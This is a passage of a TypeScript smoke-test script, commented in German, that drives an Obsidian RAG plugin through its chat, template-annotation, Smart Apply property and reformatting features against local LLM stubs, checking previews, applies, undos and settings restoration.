        if (!r.installiert) throw new Error(`Fake-Manager nicht eingebaut: ${r.grund ?? "?"}`);
        return main.evaluate<string | null>(`const p = app.plugins.plugins[${P}]; await p.resolveAndReconnectEmbedder(); await new Promise((r) => setTimeout(r, 1500)); return p.activeEmbeddingEndpoint;`);
      };
      const a = await toterStub();
      const b = await toterStub();
      const aktivA = await ausfall(a.url, true);
      const mit = await notices(main);
      const aktivB = await ausfall(b.url, false);
      const ohne = await notices(main);
      const gefragt = (await fakeManagerAufrufe(main)).length > 0;
      if (aktivA !== null || aktivB !== null || !gefragt) {
        unmeasured(ENDPUNKT, `der Ausfall kam nicht zustande (aktiv ${String(aktivA)} / ${String(aktivB)}, Manager gefragt ${String(gefragt)})`);
      } else {
        const genannt = mit.includes(a.host);
        const still = !ohne.includes(b.host) && !/endpoint/i.test(ohne);
        record(ENDPUNKT, genannt && still,
          `Meldungen an: Adresse ${a.host} ${genannt ? "genannt" : "FEHLT"} (${JSON.stringify(mit.slice(0, 200))}) · endpointNotices aus, neue Adresse ${b.host}: ${still ? "keine Meldung" : `MELDUNG ${JSON.stringify(ohne.slice(0, 200))}`}`);
      }
    } catch (e) {
      unmeasured(ENDPUNKT, `Messung abgebrochen: ${String(e)}`);
    }

    try {
      await entferneFakeManager(main, { pluginId: MGR });
      await clearNotices(main);
      await main.evaluate(`
        const p = app.plugins.plugins[${P}];
        p.llm.invalidate(); await p.resolveAndReconnectChat();
        await p.openHub("chat"); await new Promise((r) => setTimeout(r, 600));
        await ${NEU_JS}();
        const ta = document.querySelector(".okit-chat-input");
        ta.value = "Frage zum Markieren"; ta.dispatchEvent(new Event("input", { bubbles: true }));
        document.querySelector(".okit-chat-send").click();
        return true;`);
      const antwort = await pollUntil<{ wahl: string; seitenleiste: boolean }>(main, `
        const b = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
        if (!b || !(b.textContent || "").includes("Probe-Antwort")) return null;
        return { wahl: getComputedStyle(b).userSelect, seitenleiste: Boolean(b.closest(".mod-right-split, .mod-left-split")) };`, 20_000, 250);
      if (!antwort) unmeasured(MARKIEREN, "keine Antwort im Chat in 20 s");
      else if (!antwort.seitenleiste) unmeasured(MARKIEREN, "der Chat liegt nicht in einer Seitenleiste");
      else record(MARKIEREN, antwort.wahl === "text", `userSelect des Antworttexts: "${antwort.wahl}" (soll "text")`);
    } catch (e) {
      unmeasured(MARKIEREN, `Messung abgebrochen: ${String(e)}`);
    }
  } finally {
    await entferneFakeManager(main, { pluginId: MGR }).catch(() => undefined);
    await main.evaluate(`
      const p = app.plugins.plugins[${P}];
      await ${NEU_JS}();
      const alt = ${JSON.stringify(gesichert)};
      for (const [k, v] of Object.entries(alt)) { if (v === null) delete p.settings[k]; else p.settings[k] = v; }
      if (!p.settings.embeddingChoice) p.settings.embeddingChoice = {};
      if (!p.settings.chatChoice) p.settings.chatChoice = {};
      await p.saveSettings(); p.llm.invalidate();
      return true;`).catch(() => console.log("  ! Zurückschreiben nach den Welle-50-Punkten fehlgeschlagen"));
    await clearNotices(main).catch(() => undefined);
    await stub.stop();
  }
}

async function messeVorlagen(main: Cdp): Promise<void> {
  const [vPreview, vApply, vUndo, vKontrolle, dPreview, dApply] = VORLAGEN_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const VORLAGE = "Templates/Smoke annotate.md";
  const AUSSEN = "Notes/Smoke outside.md";
  const QUELLEN = [1, 2, 3].map((i) => `Notes/Smoke derive ${i}.md`);
  const ABGELEITET = "Templates/smokederive.md";
  const original = "---\ntype: smokeannot\nstatus: draft\n---\n# Title\n\n## Agenda\nbefore the meeting\n\n## Notes\n";
  const satz = (name: string) => `SMOKE ${name}`;
  const stub = await startLlmStub({
    models: ["fake-vorlage"],
    antwort: () => JSON.stringify({ headings: { h1: satz("h1"), h2: satz("h2"), h3: satz("h3") }, frontmatter: { type: satz("type"), status: satz("status") } }),
  });
  const gesichert = await main.evaluate<{ chat: string; dir: string; smart: boolean }>(`
    const p = app.plugins.plugins[${P}];
    return { chat: JSON.stringify(p.settings.chatEndpoints), dir: p.settings.templateDir, smart: p.settings.smartApplyEnabled };`);
  const shotDir = process.env.SMOKE_SHOT_DIR;
  const bild = async (name: string) => { if (shotDir) writeFileSync(`${shotDir}/${name}.png`, await capture(main)); };
  const schreibe = (pfad: string, text: string) => `
    { const a = app.vault.adapter; const alt = app.vault.getAbstractFileByPath(${JSON.stringify(pfad)}); if (alt) await app.vault.delete(alt); await app.vault.create(${JSON.stringify(pfad)}, ${JSON.stringify(text)}); }`;
  const oeffne = (pfad: string, befehl: string) => `
    document.querySelectorAll(".notice").forEach(n => n.remove());
    await app.workspace.getLeaf(false).openFile(app.vault.getAbstractFileByPath(${JSON.stringify(pfad)}), { state: { mode: "source" } });
    await new Promise(r => setTimeout(r, 600));
    app.commands.executeCommandById(${P} + ":${befehl}");
    return true;`;
  const modal = `(() => {
    const m = document.querySelector(".vault-rag-reformat-modal");
    if (!m) return null;
    const apply = m.querySelector(".modal-button-container button.mod-cta");
    if (!apply || apply.disabled) return null;
    return { titel: m.querySelector("h2")?.textContent ?? "", label: m.querySelector(".vault-rag-reformat-label")?.textContent ?? "", quelle: m.querySelector(".vault-rag-reformat-original")?.textContent ?? "", ergebnis: m.querySelector(".vault-rag-reformat-result")?.textContent ?? "" };
  })()`;
  const klickeAnwenden = `document.querySelector(".vault-rag-reformat-modal .modal-button-container button.mod-cta").click(); await new Promise(r => setTimeout(r, 1200)); return true;`;
  const lies = (pfad: string) => main.evaluate<string | null>(`return (await app.vault.adapter.exists(${JSON.stringify(pfad)})) ? await app.vault.adapter.read(${JSON.stringify(pfad)}) : null;`);
  try {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}];
      p.settings.smartApplyEnabled = true; p.settings.templateDir = "Templates";
      p.settings.chatEndpoints = [{ url: ${JSON.stringify(stub.url)}, model: "fake-vorlage" }]; await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve();
      ${schreibe(VORLAGE, original)}
      ${schreibe(AUSSEN, original)}
      await new Promise(r => setTimeout(r, 800)); return true;`);

    await main.evaluate(oeffne(VORLAGE, "annotate-template"));
    const vor = await pollUntil<{ titel: string; ergebnis: string }>(main, `return ${modal};`, 30_000, 300);
    if (!vor) { for (const n of [vPreview, vApply, vUndo]) unmeasured(n, "die Vorschau wurde nicht anwendbar (30 s)"); }
    else {
      await bild("vorlage-annotieren-vorschau");
      const stand = await lies(VORLAGE);
      record(vPreview, vor.ergebnis.includes("%% SMOKE h1 %%") && vor.ergebnis.includes("# SMOKE type") && stand === original,
        `Titel ${JSON.stringify(vor.titel)}, Hinweis in der Vorschau: ${vor.ergebnis.includes("%% SMOKE h1 %%")}, Datei unverändert: ${stand === original}`);
      await main.evaluate(klickeAnwenden);
      // Offene Notiz: der Schreibzug geht über den Editor und steht erst nach dessen Speichern auf der Platte.
      await pollUntil(main, `return (await app.vault.adapter.read(${JSON.stringify(VORLAGE)})).includes("%% SMOKE h1 %%") || null;`, 15_000, 300);
      const neu = (await lies(VORLAGE)) ?? "";
      await bild("vorlage-annotieren-angewendet");
      let i = 0;
      const zeilen = neu.split("\n");
      const erhalten = original.split("\n").every((o) => { while (i < zeilen.length && !(zeilen[i] === o || (o !== "" && zeilen[i]!.startsWith(`${o} # SMOKE `)))) i++; return i++ < zeilen.length; });
      const ueberschriften = ["h1", "h2", "h3"].every((h) => neu.includes(`%% SMOKE ${h} %%`));
      const eigenschaften = neu.includes("type: smokeannot # SMOKE type") && neu.includes("status: draft # SMOKE status");
      record(vApply, erhalten && ueberschriften && eigenschaften, `Originalzeilen erhalten: ${erhalten}, Hinweise je Überschrift: ${ueberschriften}, Kommentare je Eigenschaft: ${eigenschaften}`);
      const knopf = (await pollUntil<boolean>(main, `
        const b = [...document.querySelectorAll(".notice button")].find(x => ${JSON.stringify([EN["smartApply.undo"], DE["smartApply.undo"]])}.includes(x.textContent));
        if (!b) return null; b.click(); return true;`, 15_000, 300)) === true;
      await pollUntil(main, `return (await app.vault.adapter.read(${JSON.stringify(VORLAGE)})) === ${JSON.stringify(original)} || null;`, 15_000, 300);
      const zurueck = await lies(VORLAGE);
      record(vUndo, knopf && zurueck === original, `Rückgängig-Knopf im Hinweis: ${knopf}, Datei byte-gleich: ${zurueck === original}`);
    }

    await main.evaluate(oeffne(AUSSEN, "annotate-template"));
    await main.evaluate(`await new Promise(r => setTimeout(r, 900)); return true;`);
    const aussen = await main.evaluate<{ modal: boolean; hinweis: string }>(`
      return { modal: !!document.querySelector(".vault-rag-reformat-modal"), hinweis: [...document.querySelectorAll(".notice")].map(n => n.textContent).join(" | ") };`);
    record(vKontrolle, !aussen.modal && aussen.hinweis !== "" && (await lies(AUSSEN)) === original, `Vorschau offen: ${aussen.modal}, Hinweis ${JSON.stringify(aussen.hinweis)}`);

    await main.evaluate(`
      ${QUELLEN.map((q, i) => schreibe(q, `---\ntype: smokederive\nowner: p${i}\n---\n## Goal\ntext ${i}\n\n## Status\nmore ${i}\n`)).join("\n")}
      await new Promise(r => setTimeout(r, 1500)); return true;`);
    const vorher = stub.anfragen().filter((a) => a.route === "chat").length;
    const quellenVor = await Promise.all(QUELLEN.map(lies));
    await main.evaluate(oeffne(QUELLEN[0]!, "derive-template"));
    const d = await pollUntil<{ titel: string; label: string; quelle: string; ergebnis: string }>(main, `return ${modal};`, 30_000, 300);
    if (!d) { for (const n of [dPreview, dApply]) unmeasured(n, "die Vorschau wurde nicht anwendbar (30 s)"); }
    else {
      await bild("vorlage-ableiten-vorschau");
      const nachfragen = stub.anfragen().filter((a) => a.route === "chat").length - vorher;
      record(dPreview, nachfragen === 0 && d.ergebnis.includes("## Goal") && d.ergebnis.includes("## Status") && d.ergebnis.includes("owner") && d.label.includes("3"),
        `Label ${JSON.stringify(d.label)}, Ergebnis mit Goal/Status/owner: ${d.ergebnis.includes("## Goal")}/${d.ergebnis.includes("## Status")}/${d.ergebnis.includes("owner")}, Modellanfragen ${nachfragen}`);
      await main.evaluate(klickeAnwenden);
      await main.evaluate(`await new Promise(r => setTimeout(r, 800)); return true;`);
      await bild("vorlage-abgeleitet");
      const neu = (await lies(ABGELEITET)) ?? "";
      const quellenNach = await Promise.all(QUELLEN.map(lies));
      record(dApply, neu.includes("## Goal") && neu.includes("## Status") && JSON.stringify(quellenNach) === JSON.stringify(quellenVor),
        `${ABGELEITET}: ${neu.length} Zeichen, Quellen unverändert: ${JSON.stringify(quellenNach) === JSON.stringify(quellenVor)}`);
    }
  } finally {
    await stub.stop();
    await main.evaluate(`
      const p = app.plugins.plugins[${P}]; const g = ${JSON.stringify(gesichert)};
      document.querySelector(".vault-rag-reformat-modal")?.closest(".modal-container")?.querySelector(".modal-header-button")?.click();
      document.querySelectorAll(".notice").forEach(n => n.remove());
      app.workspace.detachLeavesOfType("markdown");
      for (const f of ${JSON.stringify([VORLAGE, AUSSEN, ABGELEITET, ...QUELLEN])}) { const x = app.vault.getAbstractFileByPath(f); if (x) await app.vault.delete(x); }
      p.settings.chatEndpoints = JSON.parse(g.chat); p.settings.templateDir = g.dir; p.settings.smartApplyEnabled = g.smart; await p.saveSettings(); p.llm.invalidate();
      return true;`).catch((e) => console.log(`  ! Zurückschreiben nach den Vorlagen-Punkten: ${String(e)}`));
  }
}

async function messeEigenschaften(main: Cdp): Promise<void> {
  const [eZeilen, eListe, eUndo, eAdditiv, eSperre, eCode, eKaestchen, eVorschau, eText] = EIGENSCHAFTEN_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const VORLAGE = "Templates/Smoke properties.md", NOTIZ = "Notes/Smoke properties.md", KLAMMER = "Notes/Smoke properties flow.md", CODE = "Notes/Smoke properties code.md", UMFORMATIEREN = "Notes/Smoke reformat.md";
  const eigenes = "```dataviewjs\neigen()\n```", antwort = "New sentence.\n\n```dataviewjs\nneu()\n```";
  const satz = "Old sentence.", umformatieren = `Before.\n\n${satz}\n\n${eigenes}\n`;
  const vorlage = "---\ntype: smokeprops\ntitle:\nstatus:\n---\n## Agenda\n\n%% points %%\n";
  const bleibt = ["type: smokeprops # kind", "aliases:\n  - Short\n  - \"Long: with colon\"", "up: \"[[Reading workflow|Workflow]]\"", "place:\n  start: {lat: 1, lon: 2}\n  name: Old Town",
    "abstract: |\n  First line\n\n  Third: line", "# period\nfrom: 2026-12-25", "\"b/c\": 1", "people:\n  - name: A\n    role: chair\n  - name: B",
    "\"status\": open", "Author:in:\n- Ada\n- Ben"];
  const klammer = "---\n{type: smokeprops, place: Vienna}\n---\nFirst point.\n\nSecond point.\n";
  const original = `---\n${bleibt.join("\n")}\ntitle:\n---\nFirst point.\n\nSecond point.\n`;
  const zaeune = ["```bash\necho one\n# second step\necho two\n```", "```python\nx = 1\n\n\ny = 2\n```", "- Step\n  ```sh\n  ls\n\n  # list again\n  ls -a\n  ```"];
  const code = `---\ntype: smokeprops\ntitle: Set\n---\nBefore the code.\n\n${zaeune.join("\n\nBetween.\n\n")}\n\nAfter the code.\n`;
  const vorschlag = process.env.SMOKE_VORSCHLAG ?? "Suggested title";
  const stub = await startLlmStub({
    models: ["fake-eigenschaften"],
    // Alle Blöcke, die im Prompt stehen, in ihrer Reihenfolge: So viele, wie das Plugin aus der Notiz gemacht hat.
    antwort: (a) => {
      const texte = ((a.json as { messages?: { content?: unknown }[] } | null)?.messages ?? []).map((m) => (typeof m.content === "string" ? m.content : "")).join("\n");
      const blocks = [...new Set([...texte.matchAll(/^(block_\d+):$/gm)].map((m) => m[1]))];
      if (blocks.length === 0) return antwort;   // kein Smart Apply: Umformatieren
      return JSON.stringify({ version: 2, sections: [{ heading: "Agenda", blocks }], unassigned: [], additions: [], frontmatter: titel ? { title: titel } : {} });
    },
  });
  let titel: { source: string; value: string; confidence?: string } | null = { source: "content", value: "First point." };
  const gesichert = await main.evaluate<{ chat: string; dir: string; smart: boolean; vorschau: boolean }>(`
    const p = app.plugins.plugins[${P}];
    return { chat: JSON.stringify(p.settings.chatEndpoints), dir: p.settings.templateDir, smart: p.settings.smartApplyEnabled, vorschau: p.settings.reformatPreview };`);
  const shotDir = process.env.SMOKE_SHOT_DIR;
  const bild = async (name: string) => { if (shotDir) writeFileSync(`${shotDir}/${name}.png`, await capture(main)); };
  const lies = (notiz = NOTIZ) => main.evaluate<string>(`return await app.vault.adapter.read(${JSON.stringify(notiz)});`);
  const kopf = () => main.evaluate<Record<string, unknown>>(`const { position, ...f } = app.metadataCache.getFileCache(app.vault.getFileByPath(${JSON.stringify(NOTIZ)}))?.frontmatter ?? {}; return JSON.parse(JSON.stringify(f));`);
  const neuLaden = async (smart: boolean) => {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}]; p.settings.smartApplyEnabled = ${smart}; await p.saveSettings();
      await app.plugins.disablePlugin(${P}); await app.plugins.enablePlugin(${P}); return true;`);
    await pollUntil(main, `return !!app.plugins.plugins[${P}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
  };
  /** Vorlage und Modus wählen, laufen lassen, bis der Vorschlag anwendbar dasteht. */
  const vorschlagen = async (modus: string[], notiz = NOTIZ): Promise<{ sichtbar: string[]; kaestchen: number; wert: string; gesperrt: string | null } | null> => {
    await main.evaluate(`
      // Derselbe Tab für jeden Durchgang: Sind alle Notizen zu, findet \`getLeaf("tab")\` keine Tab-Gruppe mehr.
      const leaf = window.__saLeaf?.parent ? window.__saLeaf : (window.__saLeaf = app.workspace.getLeaf("tab"));
      await leaf.openFile(app.vault.getFileByPath(${JSON.stringify(notiz)}), { state: { mode: "source" } });
      app.workspace.setActiveLeaf(leaf, { focus: true });
      await new Promise(r => setTimeout(r, 800));
      await app.plugins.plugins[${P}].openHub("smart-apply"); return true;`);
    const bereit = await pollUntil<boolean>(main, `
      const zeile = [...document.querySelectorAll(".vault-rag-sa-rank-row")].find(x => x.textContent.includes("Smoke properties")); if (!zeile) return null;
      zeile.click(); await new Promise(r => setTimeout(r, 500));
      const m = [...document.querySelectorAll(".vault-rag-sa-mode-btn")].find(x => ${JSON.stringify(modus)}.includes(x.textContent)); if (!m) return null;
      m.click(); await new Promise(r => setTimeout(r, 500));
      const run = document.querySelector(".vault-rag-sa-run"); if (!run || run.disabled || run.classList.contains("is-disabled")) return null;
      run.click(); return true;`, 40_000, 1000);
    const warum = async (was: string) => {
      await bild("smart-apply-eigenschaften-nicht-bereit");
      console.log(`  ! ${was}: ${await main.evaluate<string>(`
        const texte = (q) => [...document.querySelectorAll(q)].map(x => x.textContent).join(" · ").slice(0, 300);
        const run = document.querySelector(".vault-rag-sa-run");
        return JSON.stringify({ notiz: app.workspace.getActiveFile()?.path ?? null, reihen: texte(".vault-rag-sa-rank-row, .vault-rag-sa-rank-empty"), modi: texte(".vault-rag-sa-mode-btn"), lauf: run ? { gesperrt: run.disabled, klasse: run.className } : null, tab: texte("[role=tab][aria-selected=true]"), panel: texte(".vault-rag-sa-panel, .vault-rag-sa").slice(0, 200) });`)}`);
      return null;
    };
    if (bereit !== true) return await warum("Smart Apply nicht bereit");
    const da = await pollUntil<{ sichtbar: string[]; kaestchen: number; wert: string; gesperrt: string | null }>(main, `
      const a = document.querySelector(".vault-rag-sa-apply"), grund = [...document.querySelectorAll(".vault-rag-sa-guard-fail")].map(x => x.textContent).join(" | ") || null; if (!a || (a.classList.contains("is-disabled") && !grund)) return null;
      const set = document.querySelector(".vault-rag-sa-fm-set"), zeilen = [...(set?.querySelectorAll(".vault-rag-sa-fm-row") ?? [])];
      return { gesperrt: a.classList.contains("is-disabled") ? grund : null, sichtbar: zeilen.map(z => z.querySelector(".vault-rag-sa-fm-key")?.textContent ?? ""), kaestchen: set?.querySelectorAll("input[type=checkbox]").length ?? 0, wert: zeilen.map(z => z.querySelector(".vault-rag-sa-fm-prop")?.textContent ?? "").join("|") };`, 30_000, 300) ?? null;
    return da || await warum("kein Vorschlag");
  };
  const anwenden = async (fertig: string, notiz = NOTIZ): Promise<string> => {
    await main.evaluate(`document.querySelector(".vault-rag-sa-apply").click(); return true;`);
    await pollUntil(main, `return (await app.vault.adapter.read(${JSON.stringify(notiz)})).includes(${JSON.stringify(fertig)}) || null;`, 15_000, 300);
    return await lies(notiz);
  };
  try {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}];
      p.settings.templateDir = "Templates"; p.settings.chatEndpoints = [{ url: ${JSON.stringify(stub.url)}, model: "fake-eigenschaften" }]; await p.saveSettings();
      for (const [f, t] of ${JSON.stringify([[VORLAGE, vorlage], [NOTIZ, original], [KLAMMER, klammer], [CODE, code], [UMFORMATIEREN, umformatieren]])}) { const alt = app.vault.getAbstractFileByPath(f); if (alt) await app.vault.delete(alt); await app.vault.create(f, t); }
      return true;`);
    await neuLaden(true);
    const vorher = await kopf();

    const erst = await vorschlagen([EN["smartApply.modeDeterministic"], DE["smartApply.modeDeterministic"]]);
    if (!erst || erst.gesperrt !== null) for (const n of [eZeilen, eListe, eUndo]) unmeasured(n, `kein anwendbarer Vorschlag (Vorlage, Modus oder Lauf); gesperrt: ${erst?.gesperrt ?? "nein"}`);
    else {
      await bild("smart-apply-eigenschaften-vorschlag");
      record(eListe, JSON.stringify(erst.sichtbar) === JSON.stringify(["title"]), `sichtbar: ${JSON.stringify(erst.sichtbar)}`);
      const neu = await anwenden("## Agenda");
      await main.evaluate(`await new Promise(r => setTimeout(r, 1200)); return true;`);
      await bild("smart-apply-eigenschaften-angewendet");
      const nachher = await kopf(), fehlt = bleibt.filter((z) => !neu.includes(`\n${z}\n`));
      const andere = Object.keys({ ...vorher, ...nachher }).filter((k) => k !== "title" && JSON.stringify(vorher[k]) !== JSON.stringify(nachher[k]));
      record(eZeilen, fehlt.length === 0 && andere.length === 0 && nachher.title === "First point." && Object.keys(vorher).length === 11,
        `fehlende Einträge: ${JSON.stringify(fehlt)}, anders gelesen: ${JSON.stringify(andere)}, title ${JSON.stringify(nachher.title)}, ${Object.keys(vorher).length} Felder vorher`);
      await main.evaluate(`document.querySelector(".vault-rag-sa-undo").click(); return true;`);
      await pollUntil(main, `return (await app.vault.adapter.read(${JSON.stringify(NOTIZ)})) === ${JSON.stringify(original)} || null;`, 15_000, 300);
      record(eUndo, (await lies()) === original, `byte-gleich: ${(await lies()) === original}`);
    }

    titel = { source: "inferred", value: vorschlag, confidence: "hoch" };
    const zweit = await vorschlagen([EN["smartApply.modeAdditive"], DE["smartApply.modeAdditive"]]);
    if (!zweit || zweit.gesperrt !== null) for (const n of [eAdditiv, eKaestchen]) unmeasured(n, "kein anwendbarer Vorschlag im Modus Additiv");
    else {
      type Platz = { breite: number; ueber: number; getroffen: boolean; statt: string; daneben: boolean };
      const platzBei = (px: number | null) => main.evaluate<Platz | null>(`
        const seite = app.workspace.rightSplit; window.__saBreite ??= seite.size;
        seite.setSize(${JSON.stringify(px)} ?? window.__saBreite); await new Promise(r => setTimeout(r, 300));
        const k = document.querySelector(".vault-rag-sa-fm-set input[type=checkbox]"); if (!k) return null;
        k.scrollIntoView({ block: "center" });
        // Seitlich nicht mitrollen: So sieht es, wer nur nach unten rollt.
        for (let e = k.parentElement; e; e = e.parentElement) e.scrollLeft = 0;
        await new Promise(r => setTimeout(r, 200));
        const b = k.getBoundingClientRect(), e0 = k.closest(".vault-rag-sa-fm-row").querySelector(".vault-rag-sa-conf").getBoundingClientRect(), mitte = b.top + b.height / 2; let rechts = innerWidth, links = 0;
        for (let e = k.parentElement; e; e = e.parentElement) if (getComputedStyle(e).overflowX !== "visible") { const c = e.getBoundingClientRect(); rechts = Math.min(rechts, c.right); links = Math.max(links, c.left); }
        const mitten = [[b.left + 2, b.top + b.height / 2], [b.right - 2, b.top + b.height / 2]].map(([x, y]) => document.elementFromPoint(x, y));
        return { breite: Math.round(document.querySelector(".vault-rag-sa-fm-set").getBoundingClientRect().width), ueber: Math.round(Math.max(b.right - rechts, links - b.left)), daneben: mitte > e0.top && mitte < e0.bottom, getroffen: mitten.every((e) => e === k), statt: mitten.map((e) => e?.className ?? e?.tagName ?? "nichts").join(" | ") + " bei " + Math.round(b.left) + "," + Math.round(b.top) + " in " + innerWidth + "x" + innerHeight };`);
      const plaetze: (Platz | null)[] = [];
      // 200 px ist die Untergrenze, die Obsidian beim Ziehen der Leiste setzt.
      for (const px of [null, 200, 220, 260, 300, 330, 360, 400, 480, 560]) {
        plaetze.push(await platzBei(px));
        if (px === 200) await bild("smart-apply-eigenschaften-200px");
      }
      await platzBei(null);
      const schlecht = plaetze.filter((x) => x === null || x.ueber > 0 || !x.getroffen || !x.daneben);
      record(eKaestchen, schlecht.length === 0, `Feldliste ${plaetze.map((x) => x?.breite ?? "-").join(", ")} px breit; nicht in Ordnung: ${schlecht.length === 0 ? "keine" : schlecht.map((x) => (x ? `${x.breite} px (${x.ueber} px über den Rand, zu treffen ${x.getroffen} ${x.statt}, neben der Einschätzung ${x.daneben})` : "kein Kästchen da")).join("; ")}`);
      await bild("smart-apply-eigenschaften-additiv");
      const gezeigt = JSON.stringify(zweit.sichtbar) === JSON.stringify(["title"]) && zweit.kaestchen === 1 && zweit.wert.includes(vorschlag);
      if (process.env.SMOKE_VORSCHLAG) {
        const mit = await anwenden("## Agenda");
        await main.evaluate(`await new Promise(r => setTimeout(r, 1200)); return true;`);
        console.log(`  Vorschlag geschrieben als ${JSON.stringify(mit.split("\n").find((l) => l.startsWith("title:")))}, gelesen als ${JSON.stringify((await kopf()).title)}`);
      }
      await main.evaluate(`document.querySelector(".vault-rag-sa-undo")?.click(); await new Promise(r => setTimeout(r, 1500)); return true;`);
      if (process.env.SMOKE_VORSCHLAG) await vorschlagen([EN["smartApply.modeAdditive"], DE["smartApply.modeAdditive"]]);
      // Ohne Kästchen gibt es nichts abzuwählen: Der Punkt wird rot, die folgenden laufen weiter.
      const abgewaehlt = await main.evaluate<boolean>(`const k = document.querySelector(".vault-rag-sa-fm-set input[type=checkbox]"); k?.click(); await new Promise(r => setTimeout(r, 600)); return !!k;`);
      const ohne = await anwenden("## Agenda");
      record(eAdditiv, gezeigt && abgewaehlt && ohne.includes("\ntitle:\n") && !ohne.includes(vorschlag), `sichtbar ${JSON.stringify(zweit.sichtbar)}, Kästchen ${zweit.kaestchen}, Wert ${JSON.stringify(zweit.wert)}, abgewählt geschrieben: ${ohne.includes(vorschlag)}`);
    }

    titel = { source: "content", value: "First point." };
    const dritt = await vorschlagen([EN["smartApply.modeDeterministic"], DE["smartApply.modeDeterministic"]], KLAMMER);
    if (!dritt) unmeasured(eSperre, "kein Vorschlag für die Notiz mit Klammern");
    else {
      await bild("smart-apply-eigenschaften-gesperrt");
      await main.evaluate(`document.querySelector(".vault-rag-sa-apply").click(); await new Promise(r => setTimeout(r, 1500)); return true;`);
      const danach = await main.evaluate<string>(`return await app.vault.adapter.read(${JSON.stringify(KLAMMER)});`);
      record(eSperre, dritt.gesperrt?.includes("place") === true && danach === klammer, `Grund ${JSON.stringify(dritt.gesperrt)}, nach dem Klick unverändert: ${danach === klammer}`);
    }

    titel = null;
    const viert = await vorschlagen([EN["smartApply.modeDeterministic"], DE["smartApply.modeDeterministic"]], CODE);
    if (!viert || viert.gesperrt !== null) unmeasured(eCode, `kein anwendbarer Vorschlag; gesperrt: ${viert?.gesperrt ?? "nein"}`);
    else {
      const neu = await anwenden("## Agenda", CODE);
      await main.evaluate(`await new Promise(r => setTimeout(r, 1200)); return true;`);
      await bild("smart-apply-codebloecke-angewendet");
      const fehlt = zaeune.filter((z) => !neu.includes(`\n${z}\n`)).map((z) => z.split("\n")[0]);
      record(eCode, neu.includes("## Agenda") && fehlt.length === 0, `verändert: ${JSON.stringify(fehlt)}, Text danach: ${JSON.stringify(neu.slice(neu.indexOf("## Agenda"))).slice(0, 420)}`);
    }

    // Umformatieren über den Knopf im Panel. Statt eines fremden Plugins meldet sich der Treiber für die Sprache des Codeblocks an und zählt, welche Blöcke Obsidian ihm gibt.
    const gestartet = await main.evaluate<string>(`
      const p = app.plugins.plugins[${P}];
      window.__umfBloecke = []; p.registerMarkdownCodeBlockProcessor("dataviewjs", (quelle, el) => { window.__umfBloecke.push(quelle); el.setText("ran: " + quelle); });
      const leaf = window.__saLeaf?.parent ? window.__saLeaf : (window.__saLeaf = app.workspace.getLeaf("tab"));
      await leaf.openFile(app.vault.getFileByPath(${JSON.stringify(UMFORMATIEREN)}), { state: { mode: "source" } });
      app.workspace.setActiveLeaf(leaf, { focus: true }); await new Promise(r => setTimeout(r, 800));
      const ed = app.workspace.activeEditor?.editor; if (!ed) return "kein Editor";
      ed.setSelection({ line: 2, ch: 0 }, { line: 2, ch: ed.getLine(2).length });
      p.settings.reformatPreview = true; p.captureSelection(); app.commands.executeCommandById(${P} + ":open-reformat");
      await new Promise(r => setTimeout(r, 800)); p.reformatPanel?.refresh(); await new Promise(r => setTimeout(r, 300));
      let gruppe = 0; const llm = [];
      for (const n of document.querySelectorAll(".vault-rag-reformat-group-title, .vault-rag-reformat-btn")) {
        if (n.classList.contains("vault-rag-reformat-group-title")) gruppe++; else if (gruppe === 2 && !n.disabled && !n.closest(".vault-rag-reformat-freetext")) llm.push(n);
      }
      if (!llm.length) return "kein freier Knopf im Panel";
      llm[0].click(); return "";`).catch((e) => String(e));
    const gezeigt = gestartet === "" ? await pollUntil<string>(main, `
      const m = document.querySelector(".vault-rag-reformat-modal"), a = m?.querySelector(".modal-button-container button.mod-cta"); if (!a || a.disabled) return null;
      return m.querySelector(".vault-rag-reformat-result").textContent;`, 30_000, 300).catch(() => null) : null;
    if (!gezeigt) for (const n of [eVorschau, eText]) unmeasured(n, `keine Vorschau: ${gestartet || "das Ergebnis kam nicht"}`);
    else {
      await bild("umformatieren-vorschau");
      await main.evaluate(`document.querySelector(".vault-rag-reformat-modal .modal-button-container button.mod-cta").click(); return true;`);
      await pollUntil(main, `return (await app.vault.adapter.read(${JSON.stringify(UMFORMATIEREN)})).includes("New sentence.") || null;`, 15_000, 300).catch(() => false);
      const neu = await lies(UMFORMATIEREN), soll = umformatieren.replace(satz, () => gezeigt);
      record(eVorschau, neu === soll, neu === soll ? `${gezeigt.length} Zeichen gleich` : `gezeigt ${JSON.stringify(gezeigt)}, Notiz ${JSON.stringify(neu)}`);
      const gelaufen = await main.evaluate<string[]>(`
        window.__umfBloecke.length = 0;
        await window.__saLeaf.openFile(app.vault.getFileByPath(${JSON.stringify(UMFORMATIEREN)}), { state: { mode: "preview" } });
        window.__saLeaf.view.previewMode?.rerender(true); await new Promise(r => setTimeout(r, 2000));
        return [...new Set(window.__umfBloecke.map(x => x.trim()))];`);
      await bild("umformatieren-leseansicht");
      record(eText, JSON.stringify(gelaufen) === JSON.stringify(["eigen()"]), `Obsidian gab weiter: ${JSON.stringify(gelaufen)}`);
    }
  } finally {
    await stub.stop();
    await main.evaluate(`
      const p = app.plugins.plugins[${P}]; const g = ${JSON.stringify(gesichert)};
      try { window.__saLeaf?.detach(); } catch {} delete window.__saLeaf; delete window.__umfBloecke; delete window.__saBreite;
      for (const f of ${JSON.stringify([VORLAGE, NOTIZ, KLAMMER, CODE, UMFORMATIEREN])}) { const x = app.vault.getAbstractFileByPath(f); if (x) await app.vault.delete(x); }
      p.settings.chatEndpoints = JSON.parse(g.chat); p.settings.templateDir = g.dir; p.settings.reformatPreview = g.vorschau; await p.saveSettings(); p.llm.invalidate();
      return true;`).catch((e) => console.log(`  ! Zurückschreiben nach den Eigenschaften-Punkten: ${String(e)}`));
    await neuLaden(gesichert.smart).catch(() => console.log("  ! Smart Apply konnte nicht zurückgestellt werden"));
  }
}

/** Ein anderes Gerät am selben gesyncten Index-Ordner: Sein Stand wird von Node aus über `index.bin` geschrieben. Ihm fehlen zwei Zeilen dieses Geräts,
